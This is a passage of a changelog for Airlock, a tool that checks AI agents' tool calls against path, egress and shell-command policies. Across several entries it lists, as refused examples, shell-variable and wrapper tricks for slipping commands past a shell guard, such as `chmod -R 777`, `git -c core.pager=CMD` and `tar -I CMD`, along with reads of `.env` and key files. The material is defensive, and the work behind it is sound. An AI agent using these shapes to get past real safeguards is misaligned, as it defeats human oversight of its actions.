  traversing path, nested and in lists; a value nested in a path-named argument that the
  step reads as a path; and a string holding `://` as the step reads it, so a policy sees
  `<base>/https:/...` for a URL under a path name. Under a key that names no path, an
  http(s) or ws(s) URL is a fact only when its first part names an entry where the tool
  opens it. No URL's query or fragment counts toward a traversing shape, and text holding a
  web URL is read with that URL left out. A relative fact under a base directory this
  process cannot search or resolve (EACCES, EPERM, ELOOP, or one too deep to look up) is
  refused as `policy_unevaluable`, as the filesystem step refuses it.
- `airlock serve` reads `X-Airlock-Cwd` as UTF-8, and `airlock-hook --cwd` sends UTF-8. A
  working directory holding a control character (DEL and C1 included) names none.
- The CVE-2026-6980 GitPilot preset and `StdioCommandInjectionGuard`'s `cwd_allowlist` read
  a relative path argument under the door's base directory, as the filesystem step does.
- A long-lived door (`airlock serve`, `airlock run`, the gateway doors) keeps one run per
  principal and `context.session_id` (`doors/runs.py`), which every call naming that pair
  joins, so a `RunGuard`'s loops and halt latch and `reauth_on_untrusted_reinvocation`'s
  count apply across a door's calls as they do inside one `AirlockContext`. A call that
  names no session belongs to no run, as an `@Airlock` call with no context: a run guard or
  reauth policy refuses it, and it is decided with its request's metadata. The sequence
  guard, the amplification budget's ledger and the action-contradiction gate keep one trace
  per principal and session in a door, and one per principal for its calls naming no
  session. The `/v1/check`, hook and standards routes share the runs.
- A door keeps at most 1,024 runs per principal and 4,096 in all, an hour idle, and may
  drop any of them: a bound drops the least recently used run holding nothing among a
  principal's 64 oldest, else its oldest. What a dropped run's refusals must keep goes into
  a holds table keyed by principal and session, and comes back on the session's next call:
  a halt, kept for a day from when it is set however the session is used; loop trips, a
  reauth refusal and the reauth counts for the idle hour; a taint for a day. The table keeps
  at most 4,096 sessions and 4,096 counts per principal, 65,536 of each in all, and drops
  the oldest entries holding no halt first, never a halt. Only a principal whose own halts
  fill its bound is refused a new session (`door_runs_full`, retryable), and when the whole
  table holds halts only the principal holding the most; another principal is never refused
  for one principal's traffic. When a principal's own halts fill its bound, a refusal in a
  new session of that principal is not held as a halt (logged `door_halt_not_held`): the
  session is refused new runs until the principal's oldest halt expires. An engine
  adapter's store has no per-principal bound and never refuses: a table full of halts drops
  its oldest, with a warning (`run_halt_dropped`). A refusal shadow mode only records marks
  nothing, and a session id over 256 characters, which no request can name, makes no run
  and no held entry.
- The LiteLLM guardrail keeps each virtual key apart as a tenant of its own
  (`DecisionEngine.check(tenant=)`, `litellm-key:<hash>`): its runs, their bounds, its halts
  and its effect records are its own, while the policy and the audit record still see
  `airlock_agent_id`. A call whose request names a session (`x-litellm-session-id`, else
  `mcp-session-id`; one over 160 characters by its SHA-256) is decided in that session's run
  under its key. A call naming no session, every ContextForge call (its plug-in context
  carries no session), and a gateway call with no key or user are decided in a run of their
  own, as in 1.3.9, so nothing they do halts or carries to another call
  (`DecisionEngine.check(session_names_identity=True)`).
- A refusal a door makes outside the gates (arguments it cannot read, a schema it cannot
  build, `x-airlock` limits, arguments a schema's `const` or `enum` does not list, a check
  that failed, a hook's pin mismatch or path reading, `airlock run`'s unknown or app-only
  tool) halts the run when the policy's `RunGuard` says so (`halt_on`,
  `irreversible_tools`), as a gate's refusal does. So do a hook whose check failed
  (`door_hook_failed`), the LiteLLM guardrail's own refusals in a session's run
  (`litellm_check_failed`, `litellm_all_arguments_stripped`), the AuthZEN and ACS routes' own
  refusals in the request's session (`pin_pending`, `standard_check_failed`,
  `authzen_action`, `authzen_resource_type`), and every refusal an engine adapter records
  before the tool runs (`adapter_error`; a person who said no or whose approval no longer
  covers the call; an escalation nobody could be asked about; agno's
  `arguments_not_applied`), in the host's `AirlockContext` or the framework session's run.
  A result an adapter withholds after the tool ran halts nothing. Such a halt is decided
  under the policy the call was: the policy resolver is asked with the request's metadata
  and the host's context, as for the call (`halt_on_refusal(metadata=, ambient=)`).
- A door's refusal that decides the call reaches the run guard as the reason it stands for,
  while its audit record keeps `policy_indeterminate`: a tool no listing showed
  (`unknown_tool`), an app-only tool, and an AuthZEN action or resource type Airlock does
  not decide as `policy_violation`; an argument the door derives itself, a LiteLLM call
  whose every argument would be stripped, and agno's `arguments_not_applied` as
  `validation_error`. The default `halt_on` does not halt the run on them, and
  `irreversible_tools` does. Arguments a door cannot read and a check that failed halt as
  `policy_indeterminate`.
- Under an effect guard a door keeps each call's record under its principal as well as its
  `tool_call_id`, so a replay under another session of the principal is refused, as 1.3.9
  refused it. A retry of a call the door admitted in that session is refused as
  `effect_replayed`, any other recorded id as `door_replay_not_admitted` (both
  `policy_violation`), with one audit record naming the session. The record's key is
  `door:`, the SHA-256 of the principal, a colon and the `tool_call_id` as sent.
  `door_not_admitted` (`policy_indeterminate`) remains a call the door saw neither admitted
  nor refused. A record under the bare `tool_call_id` (a 1.3.9 door's in a durable store, an
  `@Airlock` call's in a shared one) is refused as `door_replay_not_admitted` too. A call
  refused after the gates gives its record back, so its retry is a first attempt, and so
  does a call the gates allowed that AuthZEN answers `false` or ACS `deny` because the
  caller cannot apply its changed arguments; a call answered `ask` keeps it, since the host
  runs the tool after asking. A run remembers its last 1,000 admitted calls; when one falls
  out or the run is dropped, the effect guard keeps the record and a retry is
  `door_replay_not_admitted`, so the default in-memory store grows for as long as the door
  runs (`[effect_guard] store_path` keeps it in a file).
- An engine adapter gives an asked call's effect record back (`DecisionEngine
  rechecks_asked_calls=True`), so a Strands call paused by an interrupt is checked again on
  resume under the same `toolUseId` rather than refused as a replay. The resumed check keeps
  it (`check(resumed=True)`), so a call the person approved is recorded and a replay of its
  `toolUseId` refused; a refusal gives it back (`ToolCallGate.withdraw`).
- A door that defers escalations to its host verifies a frozen policy at each call, as
  `@Airlock` does, so a change since `freeze()` refuses the call (`frozen_policy_digest`)
  whenever it is made; an unchanged frozen policy costs one digest per call.
- The hook and middleware adapters (Strands Agents, Microsoft Agent Framework, Haystack,
  Semantic Kernel, agno, DSPy, LlamaIndex) decide each call inside the `AirlockContext` the
  host set around the run, as `@Airlock` does: its identity, metadata and run state (halt,
  loops, data-flow taint, reauth counts, `authorize_once` grants, delegation chain). A
  context that names another agent lends its metadata and delegation ceiling, and the call
  is decided as with no context: in the run the adapter keeps for the framework's session,
  or in none. The declarations on the tool's own function (`@requires`, `@source` /
  `@sink`, `@lease_scoped`, `@reversibility`, `@argument_roles`) apply, so these adapters
  apply `data_flow_policy` and `capability_policy` as `@Airlock` does.
- The walkers' tool stand-ins, the Claude Agent SDK handler, the Google ADK shim and the
  LangGraph ToolNode proxy carry every declaration of the tool they stand in for; LangGraph's
  argument roles are merged across the tool, its functions and their `__wrapped__` chains.
- A door refuses a policy that sets `data_flow_policy`, at start (most door commands exit 2)
  and per call after a reload (`door_policy_unapplied`, audited), since a door's request
  carries no `@source` / `@sink`; it starts under `capability_policy` and says once that it
  is not applied (`GET /v1/contract` names it in `not_applied`). A `DecisionEngine` built
  directly refuses `data_flow_policy` too, unless built with `tags_unseen=False`.
- A door asks a policy resolver once per call, in the context the call is decided in, and a
  copy it makes of a policy keeps the policy's class and freeze.
- An engine adapter refuses a tool whose declarations cannot be read, whatever its attribute
  getters raise, with an audit record.
- Door contracts read a schema's `pattern` as JSON Schema reads it (ECMA-262, without the
  `u` flag) as well as pydantic-core does, and a value must match both: `\d`, `\w` and `\b`
  are ASCII, `\s` is ECMA white space and line terminators, `.` matches no line terminator,
  and a character outside the Basic Multilingual Plane counts as two UTF-16 units. The
  in-process framework adapters (LlamaIndex, Agno, Haystack, DSPy, Strands Agents, Semantic
  Kernel, Microsoft Agent Framework) read a pattern as pydantic does only, as before, an MCP
  server's schema they hand on included.
- A door reads a policy file once per check: the policy, its `[airlock]` config and the
  hook's anchoring come from one load. A `PolicyFile` subclass that overrides `__call__` or
  `config` is asked through them, as in 1.3.9. Assigning `DecisionEngine.config` drops the
  proxies built under the old config.
- `PolicyFile` and `load_policy_file` read a policy file twice, through a descriptor opened
  without blocking, and check its inode, device, size, mode, modification and change time
  again; a file changed while read is not loaded and is read again at the next check. A
  policy file that is not a regular file does not load. Each check compares the device,
  mode, change time and SHA-256, so a same-size rewrite in place within one timestamp tick
  is loaded, on a file system with one-second timestamps too.
- `PolicyFile` loads a changed file once it has settled: its bytes and mode the same at two
  checks, or modified two seconds ago or more. A file still unsettled after ten seconds
  loads as it is, and a reload loads only the bytes the settled check saw. A check that
  finds no readable file loads nothing until a later check sees the file settle. Renaming a
  complete file into place remains the safe way to change a policy. `PolicyFile` records
  the file's state before its first load, and a reload that failed is tried again at every
  check and logged once per error and file.
- A rate-limit bucket or grant revocation taken under the policy before a reload is taken
  under its replacement too, and the reverse.
- `EgressVolumeGuard` counts a buffer (`memoryview`, `mmap`, `array.array`,
  `PickleBuffer`, a ctypes array, their subclasses, nested too) by the bytes it holds, walks
  a container that exports a buffer, reads `u` and `w` arrays and ctypes wide buffers as
  UTF-16 or UTF-32, and reads a buffer for a destination URL. It refuses as
  `egress_unreadable` an object whose own `__buffer__` fails to export (raises, `TypeError`
  included, or returns no view) or exports a different number of bytes to a plain request
  than to `memoryview()`, and a URL in a ctypes unicode buffer, which ends in NUL.
- `SSRFEgressGuard.check` reads the attributes of an exact `SimpleNamespace`; other objects
  are not read, as in 1.3.9.
- `ShellCommandPolicy` judges the modules an interpreter's readings run where the
  interpreter sits. (A reading is the interpreter's words with their `$` variables empty or
  given the line's values, as in `python3 $NOPE -m MOD` or `X=-m; python3 $X MOD`.) That is
  in the directory the line has changed to, with the values the line gives, on the stdin
  the line feeds, and with what the module writes read against `redirect_deny`. A module
  sets no shell variable, so the line's variables are left as they were after its commands.
  A reading with its variables empty refuses the line for any refusal it meets, as the line
  written that way is refused, a `python -m` chain nested past the module limit included; a
  `-m` that names no module runs nothing, so `python3 "$SCRIPT" -m` stays allowed. Each
  command a module runs is walked once per place, spending characters from a budget of four
  times the line's length (at least 1,024). A line with more readings than the policy reads,
  or more work in them, is refused where one of them may run a module ("its readings run
  more modules than the policy reads").
- A reading where Python reads its program from a stdin the line does not feed, or opens a
  console, is judged on what runs first: the module a console follows
  (`python3 $X -i -m MOD`) or the file a profiler or `trace` writes
  (`-m cProfile -o FILE /dev/stdin`). A profiler's `-m` that names no module is refused,
  since the profiler still writes its output, and so is a script named as an option after a
  profiler's `--`. A command an option or a pager variable starts (`split --filter=CMD`,
  `git -c core.pager=CMD`, `git -c filter.x.clean=CMD`, `tar -I CMD`, `PAGER=CMD`) reads
  the stdin of the program that starts it, and an interpreter there that reads its program
  from stdin is refused. A `$` program's value is decided with the stdin the line feeds, as
  the written command is.
- An interpreter's readings read three more kinds of shell word: a `$` word naming the
  module Python's `-m` runs, or the module or script `runpy`, a profiler or `trace` runs,
  read in every value it may take and refused where the shell gives it a value at run time
  from the line's own words (`set -- timeit; python3 -m runpy $1 1`); a value assigned
  after a keyword or a precommand word (`{ X=-e1; }; ! node $X x.js` is refused as
  `! node -e1 x.js` is); and `$!`, read as written and as empty, as bash leaves it before a
  background job.
- `ShellCommandPolicy` reads a Python named by its path or another spelling as it reads
  `python3`: a path (`./venv/bin/python`, `C:\Python312\python.exe`), another case or suffix
  (`PYTHON3`, `python3.13t`, `python3-dbg`, `pythonw`, `python.exe`), and the `py` and
  `pyw` launchers with a version pick (`py -3`, `py -V:3.12`, `py -3.12-arm64`), a pick a
  `$` value gives included. Its modules, inline code, stdin and package installs are read
  as `python3`'s are, and an allow rule naming a Python by one spelling reads the commands
  its module runs, as `python3 *` reads python3's. An interpreter named by a path the
  policy keeps whole (`./node_modules/.bin/node`, `.venv/bin/python`) or by a free-threaded
  Python's name is read as that interpreter, in the line as written and in its readings: it
  refuses where the name does, and its module's writes and the deny and ask rules are read
  as the name's are. Such a name is no wrapper, so an allow rule for `python` or
  `python3.13` does not admit it. Also read: every console letter among Python's options
  (`-ii`, `-i -i`), a module option written before the words past the readings limit, and
  the depth a walk skipped by the module memo would reach, which counts toward the nesting
  limit. The publish-window guard reads a package install run through any of these
  spellings in a server's `command` and `args`.
- A `$` program whose value names a wrapper (env, nice, timeout, sudo, a shell, find,
  xargs), a precommand word (`command`, `builtin`, `exec -a NAME`, `time -p`) or `eval` has
  the command it runs walked where the `$` word sits: in the directory the line has changed
  to and on the line's stdin, with its writes placed there (`X=env; cd d && $X python3 -m
  venv v` is judged as `cd d && env python3 -m venv v` is). An `eval` value's text runs in
  the line's own shell and is read there; what it assigns is read as one value of several,
  never as sure. A program value assigned after a keyword (`then X=env`, `{ X=env; }`) is
  read for the writers and for the commands decided on their own.
- The text `xargs -I` replaces, where an interpreter reads an option, an option's value or
  the module Python runs, is refused as a value `read` gives there is
  (`echo -e1 | xargs -I@ node @` is refused as `node -e1` is); a marker among the program's
  own operands (`xargs -I{} python3 x.py {}`) is read as before. find's `{}` in that place
  is refused when a start may be an option (BSD's `find -f -c`, or a start the shell
  decides, such as `D=-c; find -f "$D"` or a glob). Under `-execdir` or `-okdir`, where BSD
  find passes the bare name, it is refused unless every name test of the action gives a
  name that cannot start with `-`: `find . -name 'test_*.py' -execdir python3 {} \;` is
  allowed and `find . -execdir python3 {} \;` is not. What a reading writes where
  `find -execdir` or `-okdir` runs it is held, as the words written that way are.
- Deny and ask rules also read each command with the values the line gives its `$` words
  put in, both as one word and split as an unquoted word is, as the writers' check reads
  them: with the rule `chmod -*[rR]*`, `X=-R; chmod $X 777 /tmp/x` is denied as
  `chmod -R 777 /tmp/x` is. This covers a literal array's elements (`${A[@]}`, `${A[1]}`, a
  negative index read from the end) and values assigned after a keyword; a word the line
  gives no value stays as written. A command whose `$` words take more values, or
  combinations of values, than the rules read is never read in part (more than 32
  assignments; an array of more than 256 elements or with an element holding `$`; an index
  of more than nine digits; forms past the line's character budget): it is refused as
  `unanalyzable` where a deny rule names its program, and asked about where only ask rules
  name it. `set -- -R; chmod "$@"` and `read X <<< -R` stay unread.
- A command refused while a line is walked no longer stops the walk, a refusal an
  interpreter's readings meet included (a module chain nested past the limit, more readings
  than the policy reads, a module's command the walk refuses). The rest of the line is
  still walked, its other segments and the rest of any shell text, argv or other text a
  command runs, and the first refusal is raised afterwards. A URL whose host no reading can
  judge stays the reason wherever it sits (`python3 -c 1; curl http://[::1]x/`, in either
  order), and shadow mode never waives that reason. A shape the readers do not expect is
  refused the same way rather than raised as an error.
- The install readers keep a server's reading as inline code only when the interpreter at
  the top runs that code. Inline code run by a command the interpreter starts leaves that
  command unread, and the packages read before it are named
  (`python3 -m runpy sh -c 'npx -y x@1; node -e 1'`).
- The read check keeps reading a word as written when the shell computes its value, and
  holds it: `${X%x}/.env` and an array's `$X/.env` still meet `*/.env`.

### Changed

- A `file:` URI that names no single absolute path (a relative or empty path, a host other
  than `localhost`, or a path the two readers read differently) is refused in process too,
  where 1.3.9 read a relative one from the working directory. In an argument with no path
  role and under no path-named key, text with whitespace right after `file:` (a message
  that starts with "File:") is read as prose, not as a URI, and keeps 1.3.9's verdict.
- A door refuses a call holding an unreadable `file:` URI as `uninspectable_argument` (was
  `door_error`).
- A policy engine's `arguments` fact holds the arguments as sent; a rule judging where a
  path lands reads `paths`. (1.3.9's hook doors made a top-level relative path absolute.)
- `airlock serve` reads `X-Airlock-Cwd` on every route and answers 400 for one that is not
  UTF-8.
- With no working directory named by a door's host, the `paths` fact refuses a relative
  value, except a plain word (letters, digits, `_`, `-`) under a key no word of which names
  a path. A word that is or ends with file, dir, path, folder, filename, directory, pathname
  or dirname names one (`keyfile`, `workdir`, `SSL_KEYFILE`), except profile, direction,
  directive, redirect, xpath and jsonpath; a key that `url` or `uri` ends names a URL unless
  an `or` offers a path beside it (`path_or_url`). So `{"direction": "north"}` is no fact
  there, and `{"key_file": "id_rsa"}` is refused.
- A door run keeps `reauth_on_untrusted_reinvocation` counts for at most 256 tools
  (`doors.runs.MAX_COUNTED_TOOLS`): counting one more drops the least recently counted one
  below the policy's threshold, whose next call in the session then needs no grant, as in
  1.3.9, whose doors kept no count across calls; a count at or past the threshold is never
  dropped, and a new tool that cannot be counted needs a grant.
  `AirlockContext.mark_untrusted_output` takes the policy's `threshold`.
- `airlock contextforge-plugin` and `airlock permission-prompt` start under a policy that
  sets `data_flow_policy`, print the reason on stderr and refuse every call with it, since
  their hosts run on without a plug-in that fails to start; `GET /v1/contract` answers 503
  with the reason while the policy sets it.
- The audit record of a refusal a door writes itself carries the verdict's
  `policy_digest`, an optional key the SIEM exports carry. A verdict's `policy_digest` is the
  digest of the policy the call was decided under, read when it was decided.
- `airlock red-team` runs a policy without `data_flow_policy`, with one warning naming it
  and `capability_policy`; its SARIF puts configuration caveats in
  `toolConfigurationNotifications`, carries the run's `exitCode`, and sets
  `executionSuccessful` to false for an incomplete run.
- `airlock-hook` reads a response body nested past its reader's depth as unreadable, so a
  deep 503 still reports "HTTP 503".
- A door contract whose `pattern` uses a construct with no ECMA-262 reading refuses the
  tool's schema, strict or not, naming the construct (`\A`, `\z`, `\a`, `\e`, `\U`, inline
  flags, `(?P<...>)`, `\p{...}`, `\x{...}`, `\u{...}`, `[` inside a class, a quantifier with
  nothing to repeat, an unescaped `{` read as a count such as `a{1, 2}`). A pattern inside a
  keyword a non-strict contract drops is not read, as before.
- A counted `.` or `\s` past what the ECMA reading builds refuses the schema; a
  `^.{1,n}$`-shaped length cap builds wherever 1.3.9 built it. With pydantic-core 2.50.5 a
  counted `.` builds up to 9,388 to 9,390 (10,080 to 10,082 in 1.3.9) and a counted `\s` up
  to 13,362 to 13,364 (14,528 to 14,530).
- `EgressVolumeGuard` refuses as `egress_unreadable` a buffer it cannot read (a released
  `memoryview`, a closed `mmap`), input it cannot walk again, and a buffer over 64 KiB whose
  text starts with `http:` or `https:` (read only that far). `SSRFEgressGuard` refuses a
  `SimpleNamespace` that holds itself (`deny_uninspectable`).
- A policy-file change takes effect up to one `check_interval` later (one call with an
  interval of 0), and up to ten seconds for a file that has not settled; the first load and
  `reload()` are not delayed. Once a cut save in place has loaded, the complete file waits
  one more settle, so the cut policy is served up to one `check_interval` longer than in
  1.3.9. `PolicyFile` logs `policy_file_change_pending`, `policy_file_loading_unsettled` and
  `policy_file_rewritten_in_place`, and hashes the file at a check unless its stat is
  unchanged and its last hash was taken three seconds or more after its change time (at
  every check on Windows).

### Tests

- `tests/test_path_strings_1_3_10.py`, `tests/test_base_directory_1_3_10.py` (with the
  WHATWG readings of `file:` URLs under `tests/fixtures/base_dir/`) and
  `tests/test_readings_1_3_10.py`; `tests/test_shell_command_policy_readings_1_3_10.py`.
- `tests/doors/test_serve_runs.py`, `test_run_store_keeps_refusals.py`,
  `test_door_refusals_halt_the_run.py`, `test_door_effect_replays.py`,
  `test_identity_named_runs.py`, `test_door_run_keyed_ledgers.py`,
  `test_unapplied_policy_refused.py` and `test_contract_pattern_1_3_10.py`;
  `tests/integrations/test_engine_run_context.py`, `test_langgraph_roles_merged.py`,
  `test_proxy_tags.py` and `test_tool_call_gate_unreadable_tags.py`; each engine adapter's
  real-SDK file decides a call in the host's run.

## [1.3.9] - 2026-12-20

A patch release: the coding-agent hooks read every path among a call's arguments where the
host opens it, `FilesystemPolicy`'s deny patterns read the places a path passes through on its
way, and `EgressVolumeGuard` refuses a body it cannot encode. Each reading moves a verdict
toward refusal. A differential against 1.3.8's code, identical on Python 3.12 and 3.13, moved
2,299 of 30,000 generated hook calls to refusal and none to admission, and 152 of 48,720
generated paths to refusal in `validate_path` and none to admission.

### Fixed

- The coding-agent hooks (`airlock hook`, the hook routes of `airlock serve` and Docker MCP
  Gateway's interceptor) and `airlock permission-prompt` read each path among a call's
  arguments under the call's working directory wherever it sits: nested in objects and
  lists, as a mapping key, as an argument's own name, and under every argument role the
  path check reads (`url`, `secret_ok` and `path_segment` too). A string led or ended by
  whitespace or U+FEFF is also read trimmed, as a host that trims it opens it, and a path
  written with a leading `~` both as a home path and under the working directory. A `file:`
  URI is read as the path it names and, as a tool that opens it as a path would, as written
  under the working directory; a relative one, or a relative path in a call with no working
  directory, is refused, and so is one no URL parser reads (rule `door_path_unreadable`).
  The engine decides each call first, with the arguments it got in 1.3.8, so a call it
  refuses is refused with 1.3.8's reason and reaches its alerts, quarantine, run budget,
  sequence history and decision log as before; the hook's own readings refuse a call only
  once the engine has admitted it.
- A hook refuses a call where an argument its host adapter works out for the check (the
  files a Codex patch names) differs from an argument of the same name the call carries.
- `FilesystemPolicy.deny_patterns` are also matched against the path as written (made
  absolute) and against the place of each symlink met on the way, so a link inside a
  denied directory is refused wherever it points. The places of one path share a budget of
  8.3 short-name spellings; past it the path is refused as `SHORT_NAME_LIMIT`. A list of
  eight patterns or more is first asked as one regular expression whether any pattern
  meets a path: against 8,000 patterns a path with no links takes 0.03 s (0.31 s in
  1.3.8), and one reached through 30 links 0.6 s (0.19 s in 1.3.8).
- `validate_path` gives the same refusal reason on every supported Python for a path it
  cannot resolve.
- `EgressVolumeGuard` refuses a body it cannot encode (a lone surrogate, a value whose
  `str()` raises, one nested too deep) as `egress_unreadable`, where it raised.

### Changed

- `airlock permission-prompt` receives no working directory from its host, so under a
  filesystem policy it now refuses a `~` path and a `file:` URI, as it refused a relative
  path; so does Docker MCP Gateway's interceptor run without `--cwd`.
- On Windows, where paths resolve through `os.path.realpath`, deny patterns read the
  written and the resolved path only (stated on `FilesystemPolicy`).

### Tests

- Hypothesis property suites for URL and endpoint parsing, the shell command policy's host
  check, `CodeSandboxBridgeGuard`, `ReadOnlySQLGuard` and path validation
  (`tests/fuzz/test_pbt_*.py`), and Atheris harnesses for the same five under `fuzz/`, run
  by ClusterFuzzLite.
- agent-audit-kit's example starter policy is held under `tests/fixtures/agent_audit_kit/`
  and checked with `airlock policy check` (`tests/test_scan_then_enforce_page.py`).

### Benchmarks

- Every dated row but the harness row re-run on 2026-12-20 against 1.3.8. Block rate p50
  0.0036 ms (README now "~4µs"); per-call overhead under the defaults 108 µs p50 (94 µs on
  2026-12-06); MCPTox, ToolPrivBench, the AgentDojo bound, conformance and both gateway
  arms reproduced, with one MCPTox split moving (52/257, was 51/258).

### Documentation

- SECURITY.md lists GHSA-22h9-6w6j-qh7f and GHSA-vq24-84hq-jwp7, fixed in 1.3.8, with
  their VEX documents.
- The concepts page, the shell guide and the shadow-mode page describe what 1.3.8 reads.
- `docs/security/review-wanted.md`: where outside review of the parsers helps most and how
  to report, linked from SECURITY.md and GOVERNANCE.md.
- The OWASP Agentic, LLM and MCP Top 10 matrices re-verified on 2026-12-20; the MCP08
  OpenTelemetry row now says 1.0.0 removed the `audit_otel_*` settings.

## [1.3.8] - 2026-12-20

A patch release: the URL checks and the shell policy read a URL's host in more of the
forms the clients that connect read it, and `SafePath` and `FilesystemPolicy` resolve a
path the same way on every supported Python. Each reading only moves a verdict toward
refusal. A differential against 1.3.7's code for these checks on Python 3.13, over 1,327,182
decisions (8,000 URLs through six URL checks, 138,174 generated shell lines under nine
policies and 35,616 path decisions), moved 175,489 toward refusal (an ask or a refusal),
406 of them where 1.3.7 raised, and none the other way. Six URLs holding a lone surrogate,
which 1.3.7's `EgressVolumeGuard` did not read as URLs, now make its check raise, as 30
others did in 1.3.7; `@Airlock` refuses a call whose guard raises.

### Fixed

- `SSRFEgressGuard`, `validate_endpoint`, `SafeURL` and `URLValidatorAdapter` read a URL's
  host in more of the forms a WHATWG client reads it, and refuse an authority two parsers
  read differently before any allowlist or lookup. Allowlists still match the host as
  written.
- `SSRFEgressGuard.check` reads every container the core value gates read, and refuses
  input it cannot read instead of raising.
- The shell policy reads a URL's host in more of the forms curl, wget, httpie and xh read
  it. Request data (curl's `-d` family and `-e`, wget's `--post-data`, httpie's and xh's
  request items) is read as data, as 1.3.5 read it.
- The checked facts the external policy engines read, and the egress meter, read the same
  hosts, `ws` and `wss` hosts included.
- `SafePath` and `FilesystemPolicy` resolve a path one link at a time, the same way on
  every supported Python: a symlink loop, a chain of more than 40 links or a link that
  cannot be read is refused on every version, where 3.13 and later admitted a loop. Both
  also read more of the paths that name a file another way.

### Changed

- A URL whose host no check can read is refused as unreadable before any other reason, by
  every URL check and the shell policy, and shadow mode enforces that refusal, as it
  enforces other input a gate cannot read.
- The shell policy refuses inline code given to `deno eval`, `deno repl --eval`, bun's and
  tsx's `-e` and `-p`, and a `data:` URL that deno or bun runs, as it refuses `node -e`.
- URL and path refusals name the kind of problem, never the host, the root directory,
  where a link leads or the operating system's message. The rebinding refusal names the
  resolved address, and step 5 names the argument and its list positions.
- `validate_path` refuses a written path of `PATH_MAX` bytes or more before resolving it.

### Documentation

- SECURITY.md lists GHSA-jvmx-vq39-vhr2, GHSA-mh2j-rp3q-r4rv and GHSA-hx2g-hwg8-gpxx,
  fixed in 1.3.7, with their VEX documents.
- The SQL and bridge guard pages, the shell guide and the concepts page describe what
  1.3.7 reads.

## [1.3.7] - 2026-12-20

A patch release: the path checks read a path in more of the forms a file system opens and in
more of the arguments that hold one, `ReadOnlySQLGuard` reads more of what a condition field
can hold, and `CodeSandboxBridgeGuard` reads more of the places code keeps a loader. Each
reading is added beside the 1.3.6 one, so a verdict only moves toward refusal. A
differential against 1.3.6's code for these checks, over 356,000 generated decisions
(`SafePath`, `validate_path`, the SQL and bridge guards, and 8,000 shell lines under two
policies), moved 37,399 to a refusal, 6,559 of them where 1.3.6 raised, and none the other
way.

### Added

- `benchmarks/vs_agt/`: Airlock beside Microsoft's Agent Governance Toolkit 5.0.0,
  pre-registered and deterministic. Under each project's strictest documented setting,
  Airlock refused 12/12 malformed calls and 106/106 block-rate attacks; the toolkit refused
  2/12 and 100/106; neither refused a benign call. Both handled 11/11 identity, delegation,
  Cedar and approval scenarios. Per-call overhead not measured (`n=0`, host load 19.8).
- `docs/explanation/vs-agent-governance-toolkit.md`: what the toolkit does better, what the
  run shows, and what it does not.
- `examples/agt_policy_backend.py`: Airlock's argument contract as a policy backend inside
  the toolkit's `PolicyEvaluator`. An example, not a shipped adapter.

### Fixed

- `SafePath`, `FilesystemPolicy` and the shell policy read a path in more of the spellings
  a file system opens as the same file.
- The `@Airlock` filesystem step reads more of the arguments that hold a path. Bytes under
  an argument that names no path stay content, as before.
- `ReadOnlySQLGuard` reads more of what a condition field and the keys of a mapping under a
  fragment field can hold, and refuses text it cannot read as held.
- `CodeSandboxBridgeGuard` reads a loader kept as a value in more places and literal names
  in more spellings.

### Changed

- A condition field (`where`, `filter`, `having` and their aliases) that starts with a
  statement word is read as a statement, so a bare `end`, `begin` or `analyze` there is
  refused, and so is plain text that starts with one (`Install guide`, `Reset password
  requests`). An operator with its operand keeps the word a column (`end > 5`,
  `commit IS NULL`).
- A path refusal of bytes names the argument and the kind of problem, not the bytes. A
  step-3 refusal's `to_dict()` no longer carries `resolved_path`; the log keeps it.

### Documentation

- "Scan, then enforce": agent-audit-kit in CI, a starter policy run in shadow mode, the
  refusals read from the audit log, then enforcement. A test runs each step against the
  page's own policy file.
- "Where Airlock fits": what OpenAI Agents SDK guardrails, Codex auto-review, AgentCore
  Policy and Claude Code auto mode cover and where each stops, each row sourced and dated
  (a test fails once a row is more than 92 days old), and where Airlock and the gateway
  plug-ins sit beside them.
- The skill, the marketplace listing and the awesome-list draft name all 13 `airlock hook`
  hosts and all 19 frameworks. The README's framework table has a row for each of the 19
  and links Cedar, Rego and CEL to the external-policies guide.
- Every client README gives its registry install line (the Rust client from crates.io, not
  git), and `docs/COMPATIBILITY.md` gives each framework the floor its extra requires.
- Tests: one table of frameworks, and `cli/hook._HOSTS`, hold every outward list of
  frameworks and hook hosts. The compatibility floors, the client install lines, the
  red-team adapter count and the release named beside the distribution test count are
  gated too.

## [1.3.6] - 2026-12-19

A patch release: the door decision engine, its tool contracts and `airlock run` read a
call's numbers, object keys, listed values and JSON-RPC messages the way the tool and the
client will read them, and refuse or withhold what two readers could read differently. A
differential against 1.3.5 over 72,738 checks allowed no call 1.3.5 refused, except 37
whose schemas 1.3.5 could not read and refused whole; jsonschema 4.26.0 (Draft 2020-12)
accepts the arguments forwarded for each of the 37, and for all 12,772 calls 1.3.6 allows.
Through `airlock run`, 16,722 client lines and 15,000 server lines forwarded nothing 1.3.5
refused and passed no answer 1.3.5 withheld.

### Added

- `benchmarks/benign_cost` replays AgentDojo's and AgentDyn's benign ground-truth calls
  through each preset with no model and publishes the share refused per suite, a
  deterministic bound (docs row "Benign-call cost", first run 2026-12-19).

### Fixed

- Every door (`airlock check`, `serve`, `hook`, `run` and the in-process adapters) refuses
  an argument number past 2^53 that a double does not hold exactly, and one past a
  double's range, as `number_reading`: the tool and the policy could otherwise read two
  different values. Ordinary decimals, `-0` and integers up to 2^53 pass as before, and a
  CPython built without libmpdec reads them as one built with it does.
- An object with two keys equal under casefold is refused at any depth, and an argument
  nested more than 512 levels deep is refused on every Python (from 3.14 `json` writes
  what 3.13 could not).
- A schema's `const` and `enum` are compared as the JSON values the tool receives, in
  linear time, beside other keywords and at the root; keywords without a `type` apply to
  the kinds they govern; a nested optional property no longer admits a `null` its schema
  excludes.
- `airlock run` reads every JSON-RPC message shape a client or server can send, never
  writes NaN or Infinity, masks the strings of a server's answers (the tools it lists pass
  as sent), and withholds an answer it cannot read.
- `airlock hook-lint` reports a hook timeout past a double as a finding, and
  `airlock red-team` picks baseline numbers every reader reads alike.

### Changed

- A tool listing whose schema puts `const` or `enum` beside other keywords is now read
  instead of being refused whole.
- Through `airlock run`, a server's handshake and ping answers are masked except the
  protocol version and capabilities, and an answer whose id matches no request in flight
  (including `7.0` for a request sent as `7`) is withheld.

## [1.3.5] - 2026-12-19

A patch release: the path deny lists hold the hook, plugin and MCP files of every host
Airlock has a door for, the shell policy reads a removal as a write, and the path checks read
a path in more of the spellings a file system opens as the same file. Each change only adds
refusals: two differentials against 1.3.4, of 406,470 and 380,833 decisions, found no
verdict lowered. Some ordinary lines are now asked about or denied; Changed says which
kinds.

### Fixed

